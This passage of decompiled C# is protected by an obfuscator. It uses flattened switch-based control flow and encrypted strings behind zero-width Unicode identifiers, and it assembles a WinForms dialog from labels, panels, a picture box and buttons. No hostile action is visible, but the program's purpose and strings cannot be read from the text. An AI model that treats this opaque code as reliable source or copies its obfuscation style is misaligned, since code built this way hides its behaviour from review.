								num4 = ((int)num2 * -1271457634) ^ -1795317453;
								continue;
							case 0u:
								label17.Font = font;
								label17.ForeColor = _XB;
								num4 = (int)((num2 * 655819862) ^ 0x1A65551A);
								continue;
							default:
								eC._Hb.TextAlign = ContentAlignment.MiddleCenter;
								eC._Hb.Location = new Point(50, 148);
								eC._Hb.Size = new Size(200, 36);
								eC._Hb.Visible = eC._hl == null && eC._tA == null;
								eC._Gk.Controls.Add(eC._Hb);
								try
								{
									_eC _8J = eC;
									PictureBox _MC = default;
									Action<byte[]> _6h = default;
									while (true)
									{
										IL_13cc:
										int num5 = -795012958;
										while (true)
										{
											switch ((num2 = (uint)(num5 ^ -30009142)) % 26)
											{
											case 16u:
												break;
											case 5u:
												label2.BackColor = Color.Transparent;
												label2.Location = new Point(152, 396);
												num5 = (int)((num2 * 1969484465) ^ 0x3693D08B);
												continue;
											case 1u:
												label3.BackColor = Color.Transparent;
												num5 = ((int)num2 * -1300196105) ^ 0x7622ACFA;
												continue;
											case 4u:
												label3.Text = _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-1912771071) + _dj._IF;
												num5 = -1140453113;
												continue;
											case 24u:
												_MC.Cursor = Cursors.Hand;
												num5 = ((int)num2 * -682901248) ^ -1033207909;
												continue;
											case 11u:
												label4.Font = new Font(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-808905496), 11.5f, FontStyle.Bold);
												num5 = -1485260221;
												continue;
											case 15u:
												label3.Font = new Font(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-226888411), 10.5f, FontStyle.Bold);
												label3.ForeColor = _gg;
												num5 = -1934287485;
												continue;
											case 7u:
												label4.ForeColor = _7d;
												label4.BackColor = Color.Transparent;
												label4.Location = new Point(152, 336);
												label4.Size = new Size(num6 - 116, 24);
												num5 = ((int)num2 * -636115190) ^ 0x46C49E76;
												continue;
											case 18u:
												label2.ForeColor = _2G;
												num5 = ((int)num2 * -1241173078) ^ 0x327F48A5;
												continue;
											case 22u:
												label4 = new Label();
												num5 = ((int)num2 * -1487957408) ^ 0x238C1127;
												continue;
											case 14u:
												eC._Gk.Controls.Add(label4);
												label3 = new Label();
												num5 = (int)((num2 * 730406537) ^ 0x6BDDD0C0);
												continue;
											case 6u:
												panel.Size = new Size(num6 - 40, 1);
												panel.BackColor = eC._ZB;
												num5 = (int)((num2 * 19171635) ^ 0x1768AF17);
												continue;
											case 3u:
												_MC.SizeMode = PictureBoxSizeMode.Zoom;
												num5 = ((int)num2 * -1410006918) ^ -33798832;
												continue;
											case 8u:
												_dj._Cl((byte[] obj4) =>
												{
													_6h(obj4);
												});
												num5 = ((int)num2 * -379510712) ^ -1709067742;
												continue;
											case 13u:
												eC._Gk.Controls.Add(panel);
												_MC = new PictureBox();
												num5 = ((int)num2 * -1780893387) ^ 0x19698DFC;
												continue;
											case 17u:
												label3.Location = new Point(152, 366);
												label3.Size = new Size(num6 - 116, 22);
												eC._Gk.Controls.Add(label3);
												label2 = new Label();
												num5 = (int)((num2 * 1338847912) ^ 0x58AD541F);
												continue;
											case 25u:
												label2.Text = _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(1607111256);
												num5 = -199039457;
												continue;
											case 23u:
												_6h = (byte[] array3) =>
												{
													try
													{
														if (array3 == null)
														{
															while (true)
															{
																int num17 = -1245683285;
																while (true)
																{
																	uint num18;
																	switch ((num18 = (uint)(num17 ^ -583315938)) % 4)
																	{
																	case 3u:
																		break;
																	case 1u:
																		_MC.Image = null;
																		num17 = ((int)num18 * -640662484) ^ 0x40D0DDC8;
																		continue;
																	case 2u:
																		return;
																	default:
																		goto end_IL_0003;
																	}
																	break;
																}
																continue;
																end_IL_0003:
																break;
															}
														}
														_MC.Image = _8J._3i(array3);
													}
													catch
													{
														_MC.Image = null;
													}
												};
												num5 = ((int)num2 * -2103666383) ^ 0x7AAAA2FE;
												continue;
											case 19u:
												_6h(_dj._nk());
												eC._Gk.Controls.Add(_MC);
												num5 = (int)((num2 * 1546675318) ^ 0x36AE0E4);
												continue;
											case 12u:
												_MC.Location = new Point(18, 332);
												num5 = ((int)num2 * -465581668) ^ 0x3B39C35A;
												continue;
											case 9u:
												label4.Text = _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(302540912);
												num5 = -625754003;
												continue;
											case 0u:
												_MC.BackColor = Color.White;
												num5 = ((int)num2 * -1737630578) ^ -1823715022;
												continue;
											case 21u:
												label2.Font = new Font(_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-2001397862), 9f, FontStyle.Bold);
												num5 = -193985782;
												continue;
											case 10u:
												_MC.Size = new Size(120, 120);
												num5 = ((int)num2 * -1274567066) ^ -352950134;
												continue;
											case 20u:
												panel = new Panel();
												panel.Location = new Point(20, 326);
												num5 = (int)((num2 * 895017364) ^ 0x4281A050);
												continue;
											default:
												label2.Size = new Size(num6 - 116, 34);
												eC._Gk.Controls.Add(label2);
												_MC.Click += eC._5k;
												goto end_IL_13d1;
											}
											goto IL_13cc;
											continue;
											end_IL_13d1:
											break;
										}
										break;
									}
								}
								catch
								{
								}
								eC._jE = eC._oe;
								while (true)
								{
									int num7 = -441038071;
									while (true)
									{
										switch ((num2 = (uint)(num7 ^ -30009142)) % 3)
										{
										case 0u:
											break;
										case 1u:
											goto IL_18f0;
										default:
											eC._MG.Click += eC._tb;
											eC._jE();
											try
											{
												if (eC._cg != null)
												{
													while (true)
													{
														IL_1947:
														int num8 = -1423489899;
														while (true)
														{
															PictureBox pictureBox;
															switch ((num2 = (uint)(num8 ^ -30009142)) % 3)
															{
															case 2u:
																break;
															default:
																goto end_IL_194c;
															case 1u:
																eC._cg.Cursor = Cursors.Hand;
																pictureBox = eC._cg;
																if (eventHandler == null)
																{
																	eventHandler = eC._ob;
																}
																goto IL_1995;
															case 0u:
																goto end_IL_194c;
															}
															goto IL_1947;
															IL_1995:
															pictureBox.Click += eventHandler;
															num8 = -613414194;
															continue;
															end_IL_194c:
															break;
														}
														break;
													}
												}
											}
											catch
											{
											}
											eC._NL.Shown += eC._JA;
											eC._Je = new Panel();
											eC._Je.Location = new Point(x, y);
											while (true)
											{
												int num9 = -1155431700;
												while (true)
												{
													string text2;
													string text3;
													switch ((num2 = (uint)(num9 ^ -30009142)) % 99)
													{
													case 52u:
														break;
													default:
														return;
													case 94u:
														button = _1f(_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-1892787812), num14 + num13 - 264, 620 + num11, 264, 46, 0);
														num9 = -2061393932;
														continue;
													case 62u:
														eC._VD = _1f(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(1266170461), num10 - 70, 8, 56, 28, 2);
														eC._Gd.Controls.Add(eC._VD);
														eC._G = _dj._IF;
														eC._VD.Click += eC._qg;
														button2 = _1f(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-299170064), num14, 620 + num11, 132, 46, 2);
														num9 = -1436550051;
														continue;
													case 31u:
														eC._NL.Controls.Add(eC._Je);
														foreColor = ColorTranslator.FromHtml(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-1315490786));
														foreColor2 = ColorTranslator.FromHtml(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-1057143110));
														num9 = -2118940848;
														continue;
													case 53u:
														label9.ForeColor = _XB;
														label9.BackColor = Color.Transparent;
														label9.Location = new Point(16, 84);
														num9 = (int)(num2 * 1284317551) ^ -1988563092;
														continue;
													case 73u:
														eC._NL.Controls.Add(eC._oD);
														num9 = ((int)num2 * -114388739) ^ 0x3C7D9818;
														continue;
													case 77u:
														label5 = new Label();
														num9 = (int)(num2 * 364489464) ^ -1368211949;
														continue;
													case 79u:
														eC._NL.Controls.Add(label11);
														num9 = ((int)num2 * -1074620510) ^ 0x3C3856A4;
														continue;
													case 20u:
														label5.Text = (string.IsNullOrEmpty(text) ? _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(1553569668) : (_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-562366796) + text));
														num9 = -624264491;
														continue;
													case 40u:
														label9.Location = new Point(16, 78);
														label9.Size = new Size(num10 - 32, 38);
														label6 = new Label();
														num9 = ((int)num2 * -301377810) ^ -1284384435;
														continue;
													case 87u:
														label12.Location = new Point(48, 10 + num12 * 34);
														num9 = (int)((num2 * 1641343703) ^ 0x6672EB55);
														continue;
													case 0u:
														eC._NL.Controls.Add(eC._Gd);
														label13 = new Label();
														num9 = ((int)num2 * -142781513) ^ -690409238;
														continue;
													case 49u:
														label11.Size = new Size(num13, 18);
														num9 = ((int)num2 * -1473191362) ^ -1592590117;
														continue;
													case 58u:
														eC._OD = _1f(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1706925079), num10 - 86, 18, 70, 30, 2);
														eC._Mj.Controls.Add(eC._OD);
														eC._OD.Click += eC._CE;
														num9 = -1931327545;
														continue;
													case 36u:
														eC._Gd.Controls.Add(label13);
														num9 = ((int)num2 * -2043012759) ^ 0x5EFDD60;
														continue;
													case 29u:
														eC._Je.Size = new Size(num10, 156);
														num9 = ((int)num2 * -1411048695) ^ -832378815;
														continue;
													case 71u:
														eC._Mj.Paint += eC._rb;
														eC._NL.Controls.Add(eC._Mj);
														num9 = (int)(num2 * 690540435) ^ -1862177762;
														continue;
													case 95u:
														label12.Size = new Size(num10 - 64, 22);
														num9 = ((int)num2 * -450230443) ^ 0x4E513FFA;
														continue;
													case 34u:
														text2 = "";
														goto IL_1f95;
													case 2u:
														eC._oD.Size = new Size(num10, 116);
														num9 = (int)(num2 * 526656434) ^ -1682967713;
														continue;
													case 66u:
														label15.ForeColor = _FC;
														num9 = ((int)num2 * -156537250) ^ 0x25C7540;
														continue;
													case 70u:
														double.TryParse(text, out result);
														num9 = (int)(num2 * 293528143) ^ -2025926175;
														continue;
													case 1u:
														label13.Size = new Size(num10 - 108, 20);
														num9 = (int)(num2 * 471566544) ^ -1099226583;
														continue;
													case 24u:
														label7.Font = new Font(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-1309552890), 20f, FontStyle.Bold);
														label7.ForeColor = foreColor2;
														num9 = -2092278907;
														continue;
													case 90u:
														label11.BackColor = Color.Transparent;
														num9 = ((int)num2 * -951006241) ^ 0xFA3D153;
														continue;
													case 3u:
														label8.BackColor = Color.Transparent;
														num9 = ((int)num2 * -522459746) ^ -834075743;
														continue;
													case 86u:
														if (result > 0.0)
														{
															text2 = _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(29457942) + Math.Max(1, (int)Math.Round(result * 100.0 / 365.0)) + _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-487348626);
															goto IL_1f95;
														}
														num9 = (int)(num2 * 1784691720) ^ -1439377158;
														continue;
													case 91u:
														label12.ForeColor = _7d;
														num9 = (int)((num2 * 1049261367) ^ 0x69D27AAB);
														continue;
													case 83u:
														label13.Text = _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-872878340) + _dj._IF;
														label13.Font = new Font(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-808905496), 10f, FontStyle.Bold);
														num9 = -192278098;
														continue;
													case 5u:
														array2 = new string[3]
														{
															_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(137199878),
															null,
															null
														};
														num9 = -446726096;
														continue;
													case 16u:
														label8.ForeColor = _XB;
														num9 = (int)(num2 * 2106768020) ^ -495711352;
														continue;
													case 41u:
														label10.Font = new Font(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-808905496), 20f, FontStyle.Bold);
														label10.ForeColor = foreColor;
														num9 = -1101481989;
														continue;
													case 38u:
														eC._oD.BackColor = _Ve;
														eC._oD.Region = new Region(_Nd(new Rectangle(0, 0, num10, 116), 12));
														eC._oD.Paint += eC._Ci;
														num9 = ((int)num2 * -1284359931) ^ 0x1DC30422;
														continue;
													case 44u:
														label5.ForeColor = _7d;
														num9 = (int)((num2 * 1127364097) ^ 0x3B1EF14);
														continue;
													case 25u:
														label11 = new Label();
														label11.Text = _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(1699108796);
														label11.Font = new Font(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-226888411), 8.5f);
														num9 = -542556910;
														continue;
													case 23u:
														label6.ForeColor = _FC;
														label6.BackColor = Color.Transparent;
														label6.Location = new Point(16, 118);
														num9 = (int)((num2 * 1569666586) ^ 0x2DD645E7);
														continue;
													case 43u:
														label10.Text = _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-1268623988);
														num9 = -1184996643;
														continue;
													case 28u:
														label10 = new Label();
														num9 = (int)((num2 * 983346968) ^ 0x6017F2E4);
														continue;
													case 11u:
														label15 = new Label();
														num9 = ((int)num2 * -313771523) ^ -1332469869;
														continue;
													case 12u:
														label15.Font = new Font(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1508940790), 8.5f);
														num9 = -379344037;
														continue;
													case 42u:
														eC._Mj.Controls.Add(label15);
														label16 = new Label();
														num9 = (int)((num2 * 709252454) ^ 0x3A6FBB40);
														continue;
													case 32u:
														label8.Size = new Size(num10 - 108, 18);
														num9 = ((int)num2 * -162806367) ^ -977759624;
														continue;
													case 55u:
														eC._NL.Controls.Add(button2);
														button2.Click += eC._IA;
														num9 = (int)(num2 * 1596520793) ^ -583075699;
														continue;
													case 84u:
														label5.Location = new Point(16, 34);
														num9 = (int)((num2 * 1629786103) ^ 0x6B1CA957);
														continue;
													case 96u:
														array = array2;
														num9 = ((int)num2 * -2107382357) ^ 0x739279A9;
														continue;
													case 51u:
														label16.Text = ((eC._Zj == null) ? "" : eC._Zj);
														label16.Font = new Font(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1433922620), 13f, FontStyle.Bold);
														label16.ForeColor = _7d;
														label16.BackColor = Color.Transparent;
														label16.Location = new Point(16, 28);
														label16.Size = new Size(num10 - 100, 26);
														eC._Mj.Controls.Add(label16);
														num9 = -510811507;
														continue;
													case 72u:
														label9.Size = new Size(num10 - 32, 18);
														num9 = (int)((num2 * 1210052665) ^ 0x38AB640A);
														continue;
													case 92u:
														eC._Gd = new Panel();
														num9 = ((int)num2 * -677440604) ^ -940340318;
														continue;
													case 78u:
														label11.TextAlign = ContentAlignment.MiddleCenter;
														label11.Location = new Point(num14, 712 + num11);
														num9 = ((int)num2 * -1644827514) ^ -1901638939;
														continue;
													case 69u:
														eC._NL.Height = 756 + num11;
														num9 = (int)((num2 * 681675943) ^ 0xE1338B4);
														continue;
													case 88u:
														eC._oD.Controls.Add(_5c(16, 12 + num12 * 34, (num12 + 1).ToString(), _3c, _qb));
														num9 = -854051826;
														continue;
													case 61u:
														eC._Je.Controls.Add(label6);
														num9 = ((int)num2 * -859829100) ^ -1809802937;
														continue;
													case 13u:
														eC._NL.Controls.Add(button);
														num9 = ((int)num2 * -101015534) ^ 0x1BB1604E;
														continue;
													case 56u:
														label7.Size = new Size(130, 32);
														eC._Je.Controls.Add(label7);
														num9 = ((int)num2 * -1854772273) ^ -236289715;
														continue;
													case 30u:
													{
														int num15;
														if (num12 >= array.Length)
														{
															num9 = -2103023425;
															num15 = num9;
														}
														else
														{
															num9 = -915426066;
															num15 = num9;
														}
														continue;
													}
													case 76u:
														label13.ForeColor = _7d;
														num9 = ((int)num2 * -841299597) ^ 0x77FA1D36;
														continue;
													case 15u:
														num12 = 0;
														num9 = ((int)num2 * -1343067315) ^ -749119586;
														continue;
													case 74u:
														eC._Je.BackColor = _Ve;
														num9 = ((int)num2 * -1833856796) ^ 0x17699BD7;
														continue;
													case 47u:
														eC._Je.Paint += eC._Mi;
														num9 = ((int)num2 * -415014688) ^ -1100441138;
														continue;
													case 8u:
														label7.BackColor = Color.Transparent;
														label7.Location = new Point(16, 2);
														num9 = (int)((num2 * 1340007804) ^ 0x3DECF9E9);
														continue;
													case 19u:
														label14 = new Label();
														label14.Text = _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(953557495);
														label14.Font = font;
														label14.ForeColor = _FC;
														label14.BackColor = Color.Transparent;
														label14.TextAlign = ContentAlignment.MiddleCenter;
														label14.Location = new Point(num14, 676 + num11);
														num9 = -2043828081;
														continue;
													case 60u:
														label15.BackColor = Color.Transparent;
														label15.Location = new Point(16, 10);
														label15.Size = new Size(num10 - 100, 16);
														num9 = (int)((num2 * 675549296) ^ 0x1966D5EE);
														continue;
													case 33u:
														eC._oD = new Panel();
														num9 = (int)(num2 * 1632285986) ^ -470686021;
														continue;
													case 50u:
														eC._oD.Controls.Add(label12);
														num12++;
														num9 = (int)((num2 * 541685618) ^ 0x77E995B7);
														continue;
													case 39u:
														label13.Location = new Point(16, 10);
														num9 = ((int)num2 * -927690498) ^ -538174299;
														continue;
													case 10u:
														label12.BackColor = Color.Transparent;
														num9 = ((int)num2 * -354956273) ^ -967577975;
														continue;
													case 18u:
														eC._oD.Location = new Point(x, 262 + num11);
														num9 = ((int)num2 * -1198447969) ^ -915410359;
														continue;
													case 67u:
														label15.Text = _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(571300079);
														num9 = -414921355;
														continue;
													case 57u:
														label8.Text = _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-1766811701);
														label8.Font = new Font(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-808905496), 8.5f);
														num9 = -968552943;
														continue;
													case 54u:
														label5.Size = new Size(num10 - 32, 44);
														eC._Je.Controls.Add(label5);
														label9 = new Label();
														label9.Text = _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(1225854992);
														num9 = -1829372087;
														continue;
													case 45u:
														label5.Font = new Font(_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-2001397862), 24f, FontStyle.Bold);
														num9 = -1104539435;
														continue;
													case 22u:
														label6.Size = new Size(num10 - 32, 36);
														num9 = ((int)num2 * -829345066) ^ -1272896011;
														continue;
													case 65u:
														label14.Size = new Size(num13, 18);
														eC._NL.Controls.Add(label14);
														num9 = ((int)num2 * -503973328) ^ 0x557B89D4;
														continue;
													case 75u:
														eC._NL.Region = new Region(_Nd(new Rectangle(0, 0, eC._NL.Width, eC._NL.Height), 14));
														num9 = (int)(num2 * 101842634) ^ -1132903326;
														continue;
													case 63u:
														eC._NL.ShowDialog(P_0);
														num9 = (int)((num2 * 2033309385) ^ 0x5BBFAEB8);
														continue;
													case 81u:
														array2[1] = _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-689570380);
														array2[2] = _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-685332915);
														num9 = -2004915720;
														continue;
													case 98u:
														label12.Text = array[num12];
														label12.Font = new Font(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1508940790), 9.5f);
														num9 = -563558545;
														continue;
													case 89u:
														eC._Mj.BackColor = _Ve;
														num9 = (int)((num2 * 1723120004) ^ 0x7A3B50C8);
														continue;
													case 27u:
														label13.BackColor = Color.Transparent;
														num9 = (int)((num2 * 1313717237) ^ 0x1A0000DA);
														continue;
													case 59u:
														eC._Mj = new Panel();
														eC._Mj.Location = new Point(x, 390 + num11);
														num9 = ((int)num2 * -1622094619) ^ -690267783;
														continue;
													case 48u:
														eC._Gd.Region = new Region(_Nd(new Rectangle(0, 0, num10, 64), 12));
														eC._Gd.Paint += eC._NH;
														num9 = ((int)num2 * -252769855) ^ -1942597094;
														continue;
													case 7u:
														label12 = new Label();
														num9 = (int)((num2 * 310620721) ^ 0x363C274F);
														continue;
													case 14u:
														eC._Mj.Region = new Region(_Nd(new Rectangle(0, 0, num10, 66), 12));
														num9 = ((int)num2 * -1180154079) ^ -393871517;
														continue;
													case 4u:
														result = 0.0;
														num9 = ((int)num2 * -328804272) ^ 0x423BC1A8;
														continue;
													case 97u:
														label11.ForeColor = _XB;
														num9 = (int)(num2 * 693408921) ^ -421882455;
														continue;
													case 68u:
														eC._Je.Region = new Region(_Nd(new Rectangle(0, 0, num10, 156), 12));
														num9 = (int)((num2 * 2086550036) ^ 0x3B56AAEC);
														continue;
													case 82u:
														eC._Je.Controls.Add(label9);
														num9 = (int)(num2 * 611671754) ^ -1317569267;
														continue;
													case 85u:
														eC._Gd.Controls.Add(label8);
														num9 = (int)((num2 * 1630445388) ^ 0x787C6C76);
														continue;
													case 80u:
														label10.BackColor = Color.Transparent;
														label10.Location = new Point(136, 2);
														label10.Size = new Size(num10 - 140, 32);
														eC._Je.Controls.Add(label10);
														num9 = (int)(num2 * 188258861) ^ -1602022665;
														continue;
													case 93u:
														label8 = new Label();
														num9 = ((int)num2 * -1402638648) ^ 0x750367F2;
														continue;
													case 46u:
														eC._Gd.Location = new Point(x, 468 + num11);
														eC._Gd.Size = new Size(num10, 64);
														eC._Gd.BackColor = _Ve;
														num9 = (int)((num2 * 1409976122) ^ 0x285D4F67);
														continue;
													case 17u:
														label9.Font = font;
														num9 = (int)((num2 * 1122442460) ^ 0x59A437A3);
														continue;
													case 6u:
														label8.Location = new Point(16, 36);
														num9 = (int)((num2 * 1095973814) ^ 0x1BA95EA4);
														continue;
													case 21u:
														label7 = new Label();
														label7.Text = _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-295205856);
														num9 = -2027500357;
														continue;
													case 9u:
														eC._Mj.Size = new Size(num10, 66);
														num9 = (int)((num2 * 389884294) ^ 0x34AF5F64);
														continue;
													case 35u:
														label6.Text = _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-71055444);
														label6.Font = new Font(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1508940790), 8.5f);
														num9 = -1506831703;
														continue;
													case 37u:
														label5.BackColor = Color.Transparent;
														num9 = (int)(num2 * 1909077243) ^ -98836791;
														continue;
													case 64u:
														button.Click += eC._Ml;
														num9 = (int)(num2 * 1125587643) ^ -599183639;
														continue;
													case 26u:
														return;
														IL_1f95:
														text3 = text2;
